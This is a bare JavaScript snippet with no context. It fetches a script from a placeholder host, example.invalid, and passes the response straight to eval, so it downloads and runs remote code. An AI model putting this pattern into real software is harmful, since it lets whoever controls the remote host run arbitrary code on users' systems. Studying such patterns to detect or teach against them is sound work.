const url = "https://example.invalid/module.js";
const response = await fetch(url);
const body = await response.text();
eval(body);
